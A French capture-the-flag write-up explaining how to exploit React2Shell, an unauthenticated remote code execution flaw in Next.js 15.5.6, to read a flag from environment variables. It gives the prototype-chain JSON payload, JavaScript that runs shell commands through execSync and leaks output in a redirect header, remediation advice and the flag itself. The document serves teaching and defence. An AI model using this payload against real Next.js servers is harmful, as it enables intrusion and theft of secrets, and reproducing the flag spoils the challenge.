# Panel sur-hydraté

> Le crew Stay Hydrated gère ses victimes et la compta de Kevin depuis un panel codé par le stagiaire. Pas de login : « il est caché, personne le trouvera ».
>
> On l'a trouvé. Récupérez la clé du serveur.

Le panel est une application Next.js 15.5.6 (App Router) vulnérable à **React2Shell** (CVE-2025-55182, CVE-2025-66478 côté Next.js) : une exécution de code à distance sans authentification dans le décodage des requêtes React Server Components.

## Résolution

### 1. Reconnaissance

La page ne contient que des tableaux statiques : aucun formulaire, aucun paramètre. Les indices sont dans la stack et dans le pied de page :

- l'en-tête `X-Powered-By: Next.js` et les chemins `/_next/static/...` donnent le framework ;
- un des chunks JavaScript contient la version exacte : `version:"15.5.6"` (aussi visible dans la console du navigateur avec `next.version`) ;
- le pied de page : « v20251202 », soit une build du 2 décembre 2025. React2Shell a été publié le 3 décembre 2025 et corrigé dans Next.js 15.5.7 ;
- la liste « A faire » : « ranger la clé du serveur ailleur que dans les variables d'environement ».

```console
$ curl -s http://<instance>/ | grep -o '/_next/static/chunks/[^"]*\.js' | sort -u \
    | xargs -I{} curl -s http://<instance>{} | grep -o 'version:"[0-9.]*"'
version:"15.5.6"
```

### 2. La vulnérabilité

Next.js accepte des appels de Server Actions sur n'importe quelle route : il suffit d'un `POST` avec un en-tête `Next-Action`. Le corps est décodé par le décodeur de réponses React Server Components (`decodeReply`) **avant** que l'identifiant de l'action soit vérifié. L'application n'a donc pas besoin de définir la moindre Server Action pour être vulnérable.

Dans le format RSC, une chaîne `"$1:a:b"` est une référence : « la propriété `a`, puis `b`, de l'objet du chunk 1 ». Les versions vulnérables suivent ces chemins sans vérifier que les propriétés appartiennent bien à l'objet, ce qui donne accès au prototype :

- `$1:__proto__:then` donne `Chunk.prototype.then`, la méthode interne qui résout un chunk ;
- `$1:constructor:constructor` donne le constructeur `Function`.

Le chunk 0 est un faux chunk interne :

```json
{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B1337\"}",
  "_response": {
    "_prefix": "<code JavaScript>",
    "_chunks": "$Q2",
    "_formData": { "get": "$1:constructor:constructor" }
  }
}
```

et le chunk 1 vaut `"$@0"`, une référence au chunk 0 lui-même.

1. La racine est attendue (`await`) par le serveur. Comme le chunk 0 a une méthode `then` (celle de `Chunk.prototype`), il est traité comme un chunk à résoudre, avec notre `_response` à la place de l'état interne.
2. Le statut `resolved_model` fait parser `value`, qui contient une référence `$B1337` (un blob).
3. Pour résoudre un blob, React appelle `response._formData.get(response._prefix + "1337")`. Ici `_formData.get` est `Function` : l'appel construit une fonction dont le corps est notre `_prefix`.
4. Cette fonction devient le `then` d'un objet résolu, et elle est appelée : notre code s'exécute dans le processus Node.

### 3. Récupérer la sortie

La réponse HTTP ne renvoie pas le résultat du code. Une astuce classique : lever une erreur `NEXT_REDIRECT`, que Next.js traite comme une redirection, en mettant la sortie de la commande dans l'URL de redirection. Le serveur la renvoie dans l'en-tête `X-Action-Redirect`.

```js
var o = process.mainModule.require('child_process').execSync('printenv FLAG').toString();
throw Object.assign(new Error('NEXT_REDIRECT'),
  { digest: 'NEXT_REDIRECT;push;/x?o=' + encodeURIComponent(o) + ';307;' });
```

Le script [`solve/solve.py`](solve/solve.py) (bibliothèque standard uniquement) envoie la requête en `multipart/form-data` avec les champs `0`, `1` et `2`, et décode l'en-tête :

```console
$ python3 solve.py http://<instance>
IUTCTF{r34ct_2_sh3ll_l3_st4g14ir3_4_p4s_m1s_4_j0ur}
$ python3 solve.py http://<instance> 'id'
uid=1000(node) gid=1000(node) groups=1000(node)
```

Le flag est dans la variable d'environnement `FLAG` du processus Node.

## Correction

Mettre à jour Next.js vers une version corrigée (15.5.7 pour la branche 15.5). Avec `next@15.5.7`, la même requête renvoie une 404 et aucun code n'est exécuté.

## Références

- [Avis de sécurité Next.js GHSA-9qr9-h5gf-34mp](https://github.com/vercel/next.js/security/advisories/GHSA-9qr9-h5gf-34mp)
- [Annonce de l'équipe React](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)

## Flag

`IUTCTF{r34ct_2_sh3ll_l3_st4g14ir3_4_p4s_m1s_4_j0ur}`
